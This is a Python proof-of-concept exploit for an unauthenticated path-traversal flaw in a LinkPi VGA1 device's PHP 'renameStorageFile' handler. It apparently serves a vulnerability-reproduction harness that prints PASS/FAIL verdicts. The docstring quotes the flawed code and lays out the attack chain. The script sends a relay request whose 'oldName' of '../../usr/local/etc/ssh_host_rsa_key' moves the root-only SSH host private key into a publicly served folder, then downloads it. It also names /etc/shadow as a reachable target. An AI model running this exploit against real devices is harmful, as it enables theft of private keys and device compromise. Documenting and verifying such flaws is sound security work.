#!/usr/bin/env python3
"""VULN-relay-renamestorage-oldname-traversal - LinkPi VGA1 20260930
unauthenticated path traversal in Link\\Ctx\\Root::renameStorageFile()
-> arbitrary file move into the static-served /root/usb mount -> arbitrary
file read (device SSH host private key /usr/local/etc/ssh_host_rsa_key
disclosed via /files/).

link/webflex/link/ctx/root.php (sha256 b7dd64c49c2d69f2f4a664abe43a760bc2
44203b4d2869d189dbc8a0934bfc0f, byte-identical across ENC1/ENC2/ENC9,
C3531DV200 and VGA1 20260930):

    private function resolveUsbPath($rel) {
        $base = '/root/usb';
        $rel = str_replace('\\\\', '/', (string)$rel);
        $rel = ltrim($rel, '/');
        if ($rel !== '' && (strpos($rel, '..') !== false))
            return false;
        return $rel === '' ? $base : $base . '/' . $rel;
    }

    function renameStorageFile($param) {
        $dir     = $this->resolveUsbPath(isset($param['dir']) ? $param['dir'] : '');
        $oldName = isset($param['oldName']) ? $param['oldName'] : '';
        $newName = isset($param['newName']) ? $param['newName'] : '';
        if ($dir === false || $oldName === '' || $newName === '') return ... 参数错误
        if (strpos($newName, '/') !== false || ... || strpos($newName, '..') !== false)
            return ... 名称非法
        $oldPath = $dir . '/' . $oldName;      // <-- oldName is NOT validated
        $newPath = $dir . '/' . $newName;
        if (!file_exists($oldPath)) ...
        if (!rename($oldPath, $newPath)) ...
    }

`dir` and `newName` are checked (no `..`, no `/`), but `oldName` is pasted
straight onto `$dir . '/'` and handed to rename().  `../../` in oldName
escapes /root/usb and reaches any file the PHP process (php-fpm -R, root) can
see; the file is moved INTO /root/usb, which nginx serves unauthenticated at
`/files/` (`location /files/ { alias /root/usb/; autoindex on; }`).

VGA1 `/root/.ssh/` holds only `known_hosts` (no `id_rsa`), and `/etc/shadow`
exists (mode 0400 root-only).  Its SSH host keys live in `/usr/local/etc/`
(ssh_host_rsa_key, mode 0600 root-only, 1.6 KB, `-----BEGIN RSA PRIVATE KEY-----`);
that host key is the root-only readback target here (same target as the
C3531DV200 delivery; `/etc/shadow` is an equally reachable root-only file).

Chain (all requests unauthenticated, through the nginx port 80 front-end):
  1. control: GET /dashboard.php                     -> 302 /login.php
  2. control: GET /files/<probe>.key                 -> 404 (absent before)
  3. control: same relay method with a `..` in `dir` -> rejected (参数错误)
     (shows the guard that exists on dir, absent on oldName)
  4. control: oldName that does not exist            -> 文件不存在
  5. trigger: POST /link/relay.php {"url":"root/renameStorageFile",
       "data":{"dir":"","oldName":"../../usr/local/etc/ssh_host_rsa_key",
               "newName":"<probe>.key"}}
     -> 200 "重命名成功": /usr/local/etc/ssh_host_rsa_key -> /root/usb/<probe>.key
  6. readback: GET /files/<probe>.key -> 200, RSA private key
  7. readback: GET /files/ (autoindex json) lists <probe>.key

Every request carries X-Repro-Nonce (environment REPRO_NONCE).

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
"""
import argparse
import json
import os
import secrets
import sys
import time
import traceback
import urllib.error
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    """Return (status, headers_dict, body_text). Never raises; no proxy; carries nonce."""
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def relay_call(base, func_path, data):
    payload = json.dumps({"url": func_path, "data": data})
    return http_request(base + "/link/relay.php", method="POST",
                        headers={"Content-Type": "application/json"},
                        data=payload.encode("utf-8"))


def resp_status(body):
    try:
        j = json.loads(body)
    except Exception:
        return "", ""
    if not isinstance(j, dict):
        return "", ""
    return str(j.get("status", "")), str(j.get("msg", ""))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    probe = "rn_%s" % secrets.token_hex(4)
    stolen = probe + ".key"
    victim = "../../usr/local/etc/ssh_host_rsa_key"
    checks = Checks()
    evidence_parts = []

    # 1. control: the web UI is session gated
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php -> 302 login.php (UI is session gated)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    # 2. control: the destination name is absent before the trigger
    st, _, _ = http_request(base + "/files/" + stolen)
    checks.add("control: GET /files/%s -> 404 before trigger" % stolen, st == 404, "HTTP %s" % st)

    # 3. control: `dir` carries the traversal guard (resolveUsbPath rejects '..')
    st, _, body = relay_call(base, "root/renameStorageFile",
                             {"dir": "../..", "oldName": "usr/local/etc/ssh_host_rsa_key",
                              "newName": stolen})
    stt, msg = resp_status(body)
    checks.add("control: relay root/renameStorageFile with '..' in dir is rejected",
               st == 200 and stt == "error", "HTTP %s status=%r msg=%r" % (st, stt, msg))

    # 4. control: a non-existent oldName is refused (baseline before the real path)
    st, _, body = relay_call(base, "root/renameStorageFile",
                             {"dir": "", "oldName": "no_such_%s" % secrets.token_hex(4),
                              "newName": stolen})
    stt, msg = resp_status(body)
    checks.add("control: relay root/renameStorageFile with a non-existent oldName is rejected",
               st == 200 and stt == "error", "HTTP %s status=%r msg=%r" % (st, stt, msg))

    # 5. trigger: oldName traversal -> rename /usr/local/etc/ssh_host_rsa_key into /root/usb
    st, _, body = relay_call(base, "root/renameStorageFile",
                             {"dir": "", "oldName": victim, "newName": stolen})
    stt, msg = resp_status(body)
    checks.add("trigger: relay root/renameStorageFile oldName='%s' -> moved into /root/usb" % victim,
               st == 200 and stt == "success" and "重命名成功" in body,
               "HTTP %s body[:120]=%r" % (st, body[:120]))

    # 6. readback: the moved private key is served unauthenticated by /files/
    st, _, body = http_request(base + "/files/" + stolen)
    ok = st == 200 and "PRIVATE KEY" in body
    checks.add("readback: GET /files/%s -> 200, device SSH host private key (root-only 0600 in rootfs)" % stolen,
               ok, "HTTP %s body[:60]=%r" % (st, body.strip()[:60]))
    if ok:
        evidence_parts.append("GET /files/%s -> %r" % (stolen, body.strip()[:60]))
        first = " ".join(body.strip().splitlines()[:1])
        evidence_parts.append(first)

    # 7. readback: the autoindex listing of /files/ now contains the moved file
    st, _, body = http_request(base + "/files/")
    checks.add("readback: GET /files/ (autoindex) now lists %s" % stolen,
               st == 200 and stolen in body, "HTTP %s probe_in_listing=%s" % (st, stolen in body))

    # 8. control: the web tier is unaffected
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php after trigger -> still 302 (web tier unaffected)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or
               "renameStorageFile oldName traversal moved /usr/local/etc/ssh_host_rsa_key "
               "into /root/usb -> /files/ disclosure")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
